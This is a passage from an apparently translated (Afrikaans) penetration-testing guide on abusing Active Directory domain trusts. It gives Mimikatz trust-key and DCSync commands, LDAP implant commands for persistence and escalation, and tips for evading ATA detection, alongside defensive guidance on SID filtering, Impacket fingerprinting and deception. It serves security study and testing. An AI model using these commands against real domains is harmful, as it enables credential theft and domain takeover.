nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Daar is **2 vertroude sleutels**, een vir _Kind --> Ouer_ en ’n ander een vir _Ouer_ --> _Kind_.\
> Jy kan die een wat deur die huidige domein gebruik word met hulle vind:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>SID-geskiedenis-inspuiting

Eskalereer as ’n ondernemingsadministrateur na die kind-/ouerdomein deur die trust met SID-geskiedenis-inspuiting te misbruik:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Misbruik ’n skryfbare Configuration NC

Dit is noodsaaklik om te verstaan hoe die Configuration Naming Context (NC) uitgebuit kan word. Die Configuration NC dien as ’n sentrale bewaarplek vir konfigurasiedata oor ’n woud in Active Directory (AD)-omgewings. Hierdie data word na elke Domeinbeheerder (DC) binne die woud gerepliseer, terwyl skryfbare DC's 'n skryfbare kopie van die Configuration NC onderhou. Om dit uit te buit, moet jy **SYSTEM-voorregte op 'n DC hê**, verkieslik op 'n kind-DC.

**Koppel GPO aan die wortel-DC-werf**

Die Sites-houer van die Configuration NC bevat inligting oor die werwe van alle domeingekoppelde rekenaars binne die AD-woud. Aanvallers wat met SYSTEM-voorregte op enige DC werk, kan GPO's aan die wortel-DC-werwe koppel. Hierdie handeling kan die worteldomein in gevaar stel deur beleide wat op hierdie werwe toegepas word, te manipuleer.

Vir in-diepte-inligting kan ’n mens navorsing oor [SID-filtering omseil](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4) raadpleeg.<sup>[[12]](#references)</sup> Vir ’n praktiese werksvloei vir werfskakels vanaf ’n kind-DC, sien [GPO-skakeling oor domeingrense heen vir werwe](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Kompromitteer enige gMSA in die woud**

Een aanvalvektor behels die teiken van bevoorregte gMSA's binne die domein. Die KDS Root-sleutel, wat noodsaaklik is vir die berekening van gMSA's se wagwoorde, word in die Configuration NC gestoor. Met SYSTEM-voorregte op enige DC is dit moontlik om toegang tot die KDS Root-sleutel te kry en die wagwoorde vir enige gMSA in die hele woud te bereken.

Gedetailleerde ontleding en stap-vir-stap-leiding kan hier gevind word:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Aanvullende gedelegeerde MSA-aanval (BadSuccessor – misbruik van migrasie-kenmerke):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Bykomende eksterne navorsing: [Golden gMSA Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Skemaveranderingsaanval**

Hierdie metode verg geduld, aangesien jy moet wag dat nuwe bevoorregte AD-objekte geskep word. Met SYSTEM-voorregte kan 'n aanvaller die AD-skema wysig om enige gebruiker volle beheer oor alle klasse te gee. Dit kan lei tot ongemagtigde toegang tot en beheer oor nuutgeskepte AD-objekte.

Verdere leesstof is beskikbaar oor [Skemaveranderingstrustaanvalle](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**Van DA na EA met ADCS ESC5**

Die ADCS ESC5-kwesbaarheid teiken beheer oor Public Key Infrastructure (PKI)-objekte om 'n sertifikaatsjabloon te skep wat stawing as enige gebruiker binne die woud moontlik maak. Aangesien PKI-objekte in die Configuration NC gehuisves word, maak die kompromittering van 'n skryfbare kind-DC die uitvoering van ESC5-aanvalle moontlik.

Meer besonderhede hieroor kan gelees word in [Van DA na EA met ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> In scenario's sonder ADCS kan die aanvaller die nodige komponente opstel, soos bespreek in [Eskaleer van kinddomeinadministrateurs na ondernemingsadministrateurs](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Eksterne woud-domein – eenrigting (inkomend) of tweerigting

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

In hierdie scenario word **jou domein deur 'n eksterne domein vertrou** , wat jou **onbepaalde toestemmings** daaroor gee. Jy moet vasstel **watter hoofde van jou domein watter toegang tot die eksterne domein het** en dan probeer om dit uit te buit:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Eksterne woud-domein – eenrigting (uitgaand)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

In hierdie scenario **jou domein** **vertrou** sekere **voorregte** aan 'n hoof van **verskillende domeine** toe.

Wanneer 'n **domein egter deur die vertrouende domein vertrou word** , **skep die vertroude domein 'n gebruiker** met 'n **voorspelbare naam** wat die **vertroude wagwoord as wagwoord** gebruik. Dit beteken dat dit moontlik is om **toegang tot 'n gebruiker van die vertrouende domein te kry om die vertroude domein binne te gaan** , dit te inventariseer en verdere voorregte te probeer verkry:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Nog 'n manier om die vertroude domein te kompromitteer, is om 'n [**SQL-vertroude skakel**](abusing-ad-mssql.md#mssql-trusted-links) te vind wat in die **teenoorgestelde rigting** van die domeinvertroue geskep is (wat nie baie algemeen voorkom nie).

Nog ’n manier om die vertroude domein te kompromitteer, is om te wag op ’n masjien waar ’n **gebruiker van die vertroude domein toegang kan kry** om via **RDP** aan te meld. Dan kan die aanvaller kode in die RDP-sessieproses inspuit en van daar af **toegang tot die oorsprongdomein van die slagoffer kry** .\
Verder kan die aanvaller, as die **slagoffer sy hardeskyf gemonteer het**, vanuit die **RDP-sessie** -proses **agterdeure** in die **opstartgids van die hardeskyf** stoor. Hierdie tegniek word **RDPInception** genoem.


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Versagting van misbruik van domeinvertroue

### <span class="translation-source-anchor" id="sid-filtering"></span>**SID-filtrering:**

- Die risiko van aanvalle wat die SID-geskiedeniskenmerk oor woudvertrouensverhoudings uitbuit, word deur SID-filtrering versag. Dit is by verstek op alle vertrouensverhoudings tussen woude geaktiveer. Dit berus op die aanname dat vertrouensverhoudings binne ’n woud veilig is, aangesien Microsoft die woud, eerder as die domein, as die sekuriteitsgrens beskou.
- Daar is egter ’n vangplek: SID-filtrering kan toepassings en gebruikerstoegang ontwrig, wat daartoe lei dat dit soms gedeaktiveer word.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Selektiewe verifikasie:**

- Vir vertrouensverhoudings tussen woude verseker die gebruik van selektiewe verifikasie dat gebruikers van die twee woude nie outomaties geverifieer word nie. Gebruikers benodig eerder uitdruklike toestemmings om toegang tot domeine en bedieners binne die vertrouende domein of woud te kry.
- Dit is belangrik om daarop te let dat hierdie maatreëls nie beskerming bied teen die uitbuiting van die skryfbare Configuration Naming Context (NC) of aanvalle op die vertrouensrekening nie.

[**Meer inligting oor domeinvertroue op ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>LDAP-gebaseerde misbruik van AD vanaf inplantings op die gasheer

Die [LDAP BOF-versameling](https://github.com/P0142/LDAP-Bof-Collection) herimplementeer LDAP-primitiewe in die styl van bloodyAD as x64 Beacon Object Files wat volledig binne ’n inplanting op die gasheer (bv. Adaptix C2) loop. Operateurs bou die pakket met `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, laai `ldap.axs` en roep dan `ldap <subcommand>` vanaf die baken aan. Alle verkeer gebruik die huidige aanmeldsekuriteitskonteks oor LDAP (389) met ondertekening/seëling of LDAPS (636) met outomatiese sertifikaatvertroue, dus is geen SOCKS-instaanbedieners of artefakte op skyf nodig nie.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>LDAP-opnoeming aan die inplanting se kant

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` en `get-groupmembers` los kort name/OU-paaie na volledige DN’s op en stort die ooreenstemmende voorwerpe uit.
- `get-object`, `get-attribute` en `get-domaininfo` haal arbitrêre eienskappe (insluitend sekuriteitsbeskrywers) sowel as die woud-/domeinmetadata uit `rootDSE` op.
- `get-uac`, `get-spn`, `get-delegation` en `get-rbcd` stel kandidate vir kraking, delegeringinstellings en bestaande [hulpbron-gebaseerde beperkte delegering](resource-based-constrained-delegation.md)-beskrywers direk vanaf LDAP bloot.
- `get-acl` en `get-writable --detailed` ontleed die DACL om trustees, regte (GenericAll/WriteDACL/WriteOwner/skryfregte vir eienskappe) en oorerwing te lys, wat onmiddellike teikens vir voorregte-eskalasie via ACL’s oplewer.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>LDAP-skryfprimitiewe vir eskalasie en volharding

- Voorwerpskeppings-BOF’s (`add-user`, `add-computer`, `add-group`, `add-ou`) stel die operateur in staat om nuwe sekuriteitsidentiteite of masjienrekeninge te skep waar OU-regte bestaan. `add-groupmember`, `set-password`, `add-attribute` en `set-attribute` kaap teikens direk sodra skryfeienskapsregte gevind is.
- ACL-gerigte opdragte soos `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` en `add-dcsync` omskep WriteDACL/WriteOwner op enige AD-voorwerp in wagwoordterugstellings, beheer oor groeplidmaatskap, of DCSync-replikasievoorregte sonder om PowerShell-/ADSI-artefakte agter te laat. Ooreenstemmende `remove-*`-opdragte ruim ingevoegde ACE’s op.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Delegasie, Kerberoasting en Kerberos-misbruik

- `add-spn`/`set-spn` maak ’n gekompromitteerde gebruiker onmiddellik Kerberoastbaar; `add-asreproastable` (UAC-skakeling) merk dit vir AS-REP-roasting sonder om die wagwoord aan te raak.
- Delegasiemakro’s (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) herskryf `msDS-AllowedToDelegateTo`, UAC-vlae of `msDS-AllowedToActOnBehalfOfOtherIdentity` vanaf die beacon, wat beperkte/onbeperkte/RBCD-aanvalspaaie moontlik maak en die behoefte aan afgeleë PowerShell of RSAT uitskakel.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>sidHistory-inspuiting, OU-verskuiwing en vorming van die aanvaloppervlak

- `add-sidhistory` spuit bevoorregte SID’s in die SID-geskiedenis van ’n beheerde prinsipaal in (sien [SID-geskiedenis-inspuiting](sid-history-injection.md)), wat diskrete toegangserfenis volledig oor LDAP/LDAPS bied.
- `move-object` verander die DN/OU van rekenaars of gebruikers, sodat ’n aanvaller bates onder gedelegeerde regte kan bring voordat hy `set-password`, `add-groupmember` of `add-spn` gebruik. Sien [OU-verskuiwing en oorgeërfde regte](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) vir verskuiwingstoestemmings en erfeniskontroles.
- Noukeurig afgebakende verwyderingsopdragte (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember`, ens.) maak vinnige terugrol moontlik nadat die operateur geloofsbriewe of volharding bekom het, en verminder telemetrie.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure en Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Enkele algemene verdedigingsmaatreëls

[**Kom hier meer te wete oor hoe om geloofsbriewe te beskerm.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Verdedigingsmaatreëls vir die beskerming van geloofsbriewe**

- **Beperkings vir domeinadministrateurs**: Dit word aanbeveel dat domeinadministrateurs slegs by domeinbeheerders mag aanmeld, en nie op ander gashere gebruik word nie.
- **Diensrekeningvoorregte**: Dienste behoort nie met domeinadministrateur- (DA-)voorregte uitgevoer te word nie, om sekuriteit te handhaaf.
- **Tydelike beperking van voorregte**: Vir take wat DA-voorregte vereis, behoort die duur daarvan beperk te word. Dit kan soos volg bereik word: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Versagting van LDAP-aflosaanvalle**: Ouditgebeurtenis-ID’s 2889/3074/3075 en dwing dan LDAP-ondertekening plus LDAPS-kanaalbinding op domeinbeheerders/kliënte af om LDAP-MITM-/aflospogings te blokkeer.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Protokolvlak-vingerafdrukke van Impacket-aktiwiteit

As jy algemene AD-taktieke wil opspoor, **moenie net staatmaak op artefakte wat die operateur beheer nie** , soos hernoemde binaries, diensname, tydelike bondellêers of uitvoerpaaie. Stel ’n basislyn op vir hoe wettige Windows-kliënte [Kerberos](kerberos-authentication.md)-, [NTLM](../ntlm/README.md)-, SMB-, LDAP-, DCE/RPC- en WMI-verkeer genereer, en soek dan na **eienaardighede in die implementering** wat oorbly selfs nadat die operateur `psexec.py` wysig, `wmiexec.py`, `dcomexec.py`, `atexec.py` of `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Losstaande kandidate met hoë sekerheid** (nadat dit teen jou eie basislyn bekragtig is):
  - DCE/RPC met verifikasie deur `auth_context_id = 79231 + ctx_id`
  - DCE/RPC-verifikasiestopsel gevul met `0xff`
  - LDAP Kerberos-bindings wat ’n rou Kerberos `AP-REQ` direk in SPNEGO `mechToken` plaas
  - SMB2/3-onderhandelingsversoeke met ASCII-agtige `ClientGuid`-waardes
  - WMI `IWbemLevel1Login::NTLMLogin` wat die nie-standaard naamruimte `//./root/cimv2` gebruik
  - Hardgekodeerde Kerberos-noncewaardes
- **Beter as korrelasie-/puntetoekenningskenmerke**:
  - Skaars of gedupliseerde Kerberos-etype-lyste, ongewone of ontbrekende `PA-DATA`, of TGS-REQ-etype-volgorde wat van dié van oorspronklike Windows verskil
  - NTLM Type 1-boodskappe sonder weergawe-inligting of Type 3-boodskappe met nulgasheername
  - Rou NTLMSSP wat in DCE/RPC gedra word in plaas van SPNEGO, ontbrekende DCE/RPC-verifikasievoetskrifte, of SPNEGO/Kerberos-OID-wanpassings
  - Verskeie van hierdie eienskappe vanaf dieselfde gasheer/gebruiker/sessie/tydvenster is baie sterker as enige enkele swak veld
- **Gebruik as verryking, nie as selfstandige waarskuwings nie**:
  - Versteklêername, uitvoerpaaie, ewekansige diensname, tydelike bondellêername, verstekrekenaarrekeningname en nutsmiddelspesifieke HTTP/WebDAV/RDP/MSSQL-stringe
  - Dit is maklik vir operateurs om te verander en word die beste gebruik om te verduidelik waarom ’n kruisprotokolgroep verdag is
- **Operasionele notas**:
  - Sommige van hierdie seine vereis gedekripteerde verkeer, [PCAP/Zeek-ontleding](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW of sigbaarheid aan die dienskant
  - Valideer teen Samba-/Linux-kliënte, toestelle en verouderde sagteware voordat dit tot waarskuwings verhef word
  - Bevorder opsporings van verryking -> ondersoek -> waarskuwing namate jy vertroue in die basislyn opbou

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Implementering van misleidingstegnieke**

- Die implementering van misleiding behels die stel van lokvalle, soos lokgebruikers of lokrekenaars, met kenmerke soos wagwoorde wat nie verval nie of as Trusted for Delegation gemerk is. ’n Gedetailleerde benadering sluit in om gebruikers met spesifieke regte te skep of hulle by groepe met hoë voorregte te voeg.<sup>[[2]](#references)</sup>
- ’n Praktiese voorbeeld behels die gebruik van nutsmiddels soos: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Meer inligting oor die ontplooiing van misleidingstegnieke is beskikbaar by [Deploy-Deception op GitHub](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Identifisering van misleiding**

- **Vir gebruikerobjekte**: Verdagte aanduidings sluit atipiese ObjectSID, ongereelde aanmeldings, skeppingsdatums en lae tellings van verkeerde wagwoorde in.
- **Algemene aanduidings**: Die vergelyking van eienskappe van moontlike lokobjekte met dié van egte objekte kan teenstrydighede aan die lig bring. Nutsmiddels soos [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) kan help om sulke misleiding te identifiseer.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Omseiling van opsporingstelsels**

- **Microsoft ATA-opsporingsomseiling**:
  - **Gebruikerenumerasie**: Vermy sessie-enumerasie op domeinbeheerders om ATA-opsporing te voorkom.
  - **Kaartjie-impersonering**: Die gebruik van **aes** -sleutels vir die skep van kaartjies help om opsporing te ontduik deur nie na NTLM af te gradeer nie.
  - **DCSync-aanvalle**: Dit word aangeraai om dit vanaf ’n nie-domeinbeheerder uit te voer om ATA-opsporing te vermy, aangesien direkte uitvoering vanaf ’n domeinbeheerder waarskuwings sal aktiveer.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [’n Gids vir die aanval van domeinvertrouensverhoudings](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Vervalsing van vertrouensverhoudings vir misleiding in Active Directory](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [Van domeinadministrateur tot ondernemingsadministrateur](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [LDAP BOF-versameling – LDAP-gereedskapstel in geheue vir Active Directory-uitbuiting](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! Ontginning van NTLM-hashes as ’n woordelys](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF (NetExec AD-laboratorium) – Pirates](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Ontleding van Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: Oorname van Active Directory-rekeninge via Netlogon](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - Hoe om die veranderinge in Netlogon-veilige-kanaalverbindings wat met CVE-2020-1472 verband hou, te bestuur](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [’n Reis deur vergete nul-sessies en MS-RPC-koppelvlakke](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [SID-filter as sekuriteitsgrens tussen domeine? (Deel 4) - Navorsing oor die omseiling van SID-filtrering](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [SID-filter as sekuriteitsgrens tussen domeine? (Deel 5) - Golden GMSA-vertrouensaanval - van kind na ouer](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [SID-filter as sekuriteitsgrens tussen domeine? (Deel 6) - Skemaveranderingsvertrouensaanval - van kind na ouer](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [Van DA na EA met ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [Verhoging van kinderdomeinadministrateurs na ondernemingsadministrateurs binne 5 minute deur AD CS te misbruik: ’n opvolg](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [’n ACE in die mou: Ontwerp van agterdeure met Active Directory-DACL’s](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Bronkode van die NetExec pre2k-module](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - msDS-GroupMSAMembership-kenmerk](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB Seerower](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
